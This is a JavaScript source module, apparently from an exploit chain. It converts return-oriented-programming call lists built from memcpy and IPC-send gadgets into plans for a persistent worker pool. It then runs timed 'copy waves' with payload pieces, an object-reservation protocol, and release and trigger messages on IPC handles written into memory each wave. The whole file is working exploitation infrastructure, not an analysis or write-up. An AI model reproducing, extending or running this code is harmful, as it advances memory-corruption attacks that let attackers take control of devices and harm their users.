/*
 * Resident VM plans for the main copy wave.
 *
 * `helpers/wave.mjs` builds one call list per role for the raw ROP executor. This module compiles
 * those lists for the persistent VM worker pool without changing the wave's geometry: the active
 * roles keep their order, their call count and their send indices, so the four guards, the two
 * payload pieces, the 0x670 marker and the 59-object reservation protocol stay exactly as the
 * host calibrated them.
 *
 * Two raw frame patches become dynamic VM arguments:
 *
 *   - W9 (release) and W12 (trigger) send on a handle that changes every wave. Their SEND reads
 *     the handle from a slot the host writes before each wave, replacing the frameArgSlot patch.
 *   - W12's abort guards used to copy a sampled flag into the length slot of the next memcpy. The
 *     VM reads the sampled word directly as the copy length, and the step that carried the patch
 *     becomes a zero-length memcpy, so every plan index and send index stays stable.
 *
 * A wave's results are gathered from the pool bank into the existing evidence frames, which lets
 * the unchanged analyzeWave read ticks, send codes and replies exactly as it does after a raw wave.
 */

import coreRuntime from "../runtime.mjs";
import {
    advanceFieldWorkerPool,
    createFieldWorkerPool,
    launchFieldWorkerPool,
    readFieldWorkerResult,
    resetFieldWorkerPool,
    startFieldWorkerPool,
    stopFieldWorkerPool,
    waitFieldWorkerPool
} from "./worker-pool.mjs";

const {
    GADGET_MEMCPY,
    IPC_SEND_DISPATCHER,
    allocPage,
    write32,
    write64,
    writeDomainRequestHeader
} = coreRuntime;

const SEND_FN = Number(IPC_SEND_DISPATCHER);
const MCPY_FN = Number(GADGET_MEMCPY);
const FRAME_RESULT_OFFSET = 0x800;

function callFunction(call) {
    return Number(call?.function ?? call?.fn);
}

function isSend(call) {
    return callFunction(call) === SEND_FN;
}

function isMcpy(call) {
    return callFunction(call) === MCPY_FN;
}

function bigArgument(call, index) {
    return BigInt(call.args[index] ?? 0);
}

function findLastSendIndex(plan) {
    let last = -1;

    for (let index = 0; index < plan.length; index++) {
        if (isSend(plan[index])) {
            last = index;
        }
    }

    return last;
}

function isAbortGuardHead(call, next) {
    return isMcpy(call) &&
        bigArgument(call, 0) === 0n &&
        bigArgument(call, 2) === 4n &&
        isMcpy(next) &&
        bigArgument(next, 0) !== 0n &&
        bigArgument(next, 2) === 0n;
}

function convertAbortGuard(call, next, converted) {
    const flagAddress = Number(bigArgument(call, 1));
    const triggerBuf = bigArgument(next, 0);
    const zeroByte = bigArgument(next, 1);

    converted.push({
        function: MCPY_FN,
        args: [Number(triggerBuf), Number(zeroByte), {u32: flagAddress}, 0]
    });
    converted.push({
        function: MCPY_FN,
        args: [Number(zeroByte), Number(zeroByte), 0, 0]
    });
    return {flagAddress, triggerBuf: Number(triggerBuf), zeroByte: Number(zeroByte)};
}

function convertPlan(plan, guards) {
    const converted = [];

    for (let index = 0; index < plan.length; index++) {
        const call = plan[index];
        const next = plan[index + 1];

        if (isAbortGuardHead(call, next)) {
            guards.push(convertAbortGuard(call, next, converted));
            index++;
            continue;
        }

        converted.push({
            function: callFunction(call),
            args: call.args.slice()
        });
    }

    return converted;
}

function replaceLastSendHandle(plan, slot) {
    const sendIndex = findLastSendIndex(plan);

    if (sendIndex < 0) {
        throw new Error("VM wave role has no send to receive a handle slot");
    }

    plan[sendIndex] = {
        ...plan[sendIndex],
        args: [{u32: Number(slot)}, ...plan[sendIndex].args.slice(1)]
    };
    return sendIndex;
}

/*
 * Build the VM worker plans for the active roles.
 *
 * The returned `workerPlans` follow the pool's worker order, not the role slot order: worker 0
 * is the first role in `roles`, which is also the highest-priority role. `sendIndices` keeps the
 * original 13-slot layout because the host analysis and the packet builders index by role.
 */
export function buildVmWavePlans({plans, roles, handleSlots}) {
    if (!Array.isArray(plans) || plans.length < 13) {
        throw new Error("VM wave needs the thirteen role plans");
    }

    if (!Array.isArray(roles) || roles.length === 0) {
        throw new Error("VM wave needs at least one active role");
    }

    const slotByRole = new Map();

    if (handleSlots?.release !== undefined) {
        slotByRole.set(9, handleSlots.release);
    }

    if (handleSlots?.trigger !== undefined) {
        slotByRole.set(12, handleSlots.trigger);
    }

    /* Array.from keeps the thirteen slots dense with -1 where a plan is missing. */
    const sendIndices = Array.from(plans, plan => plan ? findLastSendIndex(plan) : -1);
    const workerPlans = [];
    const guards = [];
    const roleByWorker = Object.create(null);
    const seen = new Set();

    for (let workerIndex = 0; workerIndex < roles.length; workerIndex++) {
        const role = roles[workerIndex];

        if (!Number.isInteger(role) || role < 0 || role >= plans.length) {
            throw new Error("VM wave role is outside the plan range: " + role);
        }

        if (seen.has(role)) {
            throw new Error("VM wave role is listed twice: " + role);
        }

        seen.add(role);

        const source = plans[role];
        const roleGuards = [];
        const vmPlan = convertPlan(source, roleGuards);

        if (vmPlan.length !== source.length) {
            throw new Error("VM wave converted plan changed its length: " + role);
        }

        if (slotByRole.has(role)) {
            replaceLastSendHandle(vmPlan, slotByRole.get(role));
        }

        if (findLastSendIndex(vmPlan) !== sendIndices[role]) {
            throw new Error("VM wave converted plan moved its send index: " + role);
        }

        vmPlan.role = role;
        workerPlans.push(vmPlan);
        roleByWorker[workerIndex] = role;

        for (const guard of roleGuards) {
            guards.push({...guard, role});
        }
    }

    return {workerPlans, roles: roles.slice(), roleByWorker, sendIndices, abortGuards: guards};
}

/*
 * Install the persistent pool during setup, so the resident-code scan and the program build stay
 * outside every copy window. The pool stays unlaunched until the copy phase; the pin and warm-up
 * waves keep their raw workers.
 */
export function createVmCopyWaveExecutor({plans, config, gates, scheduling, waveData, REQ}) {
    const roles = config.workerRoles.slice();
    const handlePage = Number(allocPage(0x1000));
    const handleSlots = {
        release: handlePage,
        trigger: handlePage + 8
    };
    const layoutStartedAt = Date.now();
    const layout = buildVmWavePlans({plans, roles, handleSlots});
    const layoutMs = Date.now() - layoutStartedAt;
    const completionGates = gates.vmPoolCompletionGates;
    const stopFlag = gates.vmPoolStopFlag;

    if (!Array.isArray(completionGates) || completionGates.length < roles.length) {
        throw new Error("VM copy wave needs one completion gate per worker role");
    }

    const workersStartedAt = Date.now();
    const pool = createFieldWorkerPool({
        plans: layout.workerPlans,
        gates: {
            masterGate: gates.masterGate,
            alternateMasterGate: gates.alternateMasterGate,
            poolCompletionGates: completionGates,
            poolStopFlag: stopFlag,
            compoundRunFlag: gates.compoundRunFlag
        },
        scheduling
    });
    const workersMs = Date.now() - workersStartedAt;

    return {
        pool,
        layout,
        roles,
        handleSlots,
        waveData,
        releasePacket: REQ?.[9] ?? 0,
        buildMs: {layout: layoutMs, workers: workersMs, install: pool.installMs}
    };
}

/* Start the persistent workers; they park on the first start gate until a wave opens it. */
export function launchVmCopyWavePool(executor) {
    if (executor.pool.launched) {
        return {ok: true};
    }

    const launched = launchFieldWorkerPool(executor.pool);

    if (!launched.ok) {
        return {
            ok: false,
            error: launched.error || "VM copy wave pool did not launch",
            role: launched.role,
            workerStateSafe: false
        };
    }

    return {ok: true};
}

function makeWaveResult(expectedWorkers, completed) {
    const count = completed ? expectedWorkers : 0;

    return {
        created: count,
        pinned: count,
        started: count,
        done: count,
        joined: count,
        workerStateSafe: completed,
        signalResult: 0
    };
}

/*
 * Copy the current generation's plan results into the evidence frames analyzeWave reads.
 * Logical plan index p lands in frame slot p: the pool result bank starts at body index 0 for
 * plan index 1, and the host reader indexes frames by logical call position.
 */
function gatherVmWaveEvidence(executor, generation) {
    const frames = executor.waveData?.frames;

    if (!Array.isArray(frames)) {
        return {roles: 0};
    }

    let roles = 0;

    for (let workerIndex = 0; workerIndex < executor.layout.roles.length; workerIndex++) {
        const role = executor.layout.roles[workerIndex];
        const frameInfo = frames[role];

        if (!frameInfo || !frameInfo.frame) {
            continue;
        }

        const plan = executor.layout.workerPlans[workerIndex];
        const frameBase = BigInt(frameInfo.frame);

        for (let planIndex = 1; planIndex < plan.length; planIndex++) {
            const value = readFieldWorkerResult(executor.pool, generation, workerIndex, planIndex);

            write64(frameBase + BigInt(FRAME_RESULT_OFFSET + planIndex * 8), value);
        }

        roles++;
    }

    return {roles};
}

/*
 * Run one copy wave on the persistent pool.
 *
 * The caller has already restored the packets and configured the payload. This function resets
 * the pool generation, writes the release header and the per-wave handles, opens the start gate,
 * waits for every worker's completion signal and gathers the evidence frames.
 */
export function runVmCopyWave(executor, options = {}) {
    const {group, triggerHandle,
        expectedWorkers = executor.roles.length, timeoutMs} = options;

    if (!executor.pool.launched) {
        const launched = launchVmCopyWavePool(executor);

        if (!launched.ok) {
            return {...launched, wave: makeWaveResult(expectedWorkers, false)};
        }
    }

    const pool = executor.pool;
    const generation = pool.generation;

    resetFieldWorkerPool(pool);

    if (group) {
        if (executor.releasePacket) {
            writeDomainRequestHeader(BigInt(executor.releasePacket), group.outer);
        }

        write32(BigInt(executor.handleSlots.release), BigInt(group.session));
    }

    write32(BigInt(executor.handleSlots.trigger), BigInt(triggerHandle));

    startFieldWorkerPool(pool);

    const waited = waitFieldWorkerPool(pool, timeoutMs);

    if (!waited.ok) {
        return {
            ok: false,
            error: waited.error,
            finished: waited.finished,
            generation,
            workerStateSafe: false,
            wave: makeWaveResult(expectedWorkers, false)
        };
    }

    const gathered = gatherVmWaveEvidence(executor, generation);

    advanceFieldWorkerPool(pool);

    return {
        ok: true,
        generation,
        gathered,
        workerStateSafe: true,
        wave: makeWaveResult(expectedWorkers, true)
    };
}

/* Stop and join the persistent workers; safe to call when the pool was never launched. */
export function stopVmCopyWaveExecutor(executor) {
    if (!executor?.pool) {
        return {ok: true, terminals: []};
    }

    return stopFieldWorkerPool(executor.pool);
}

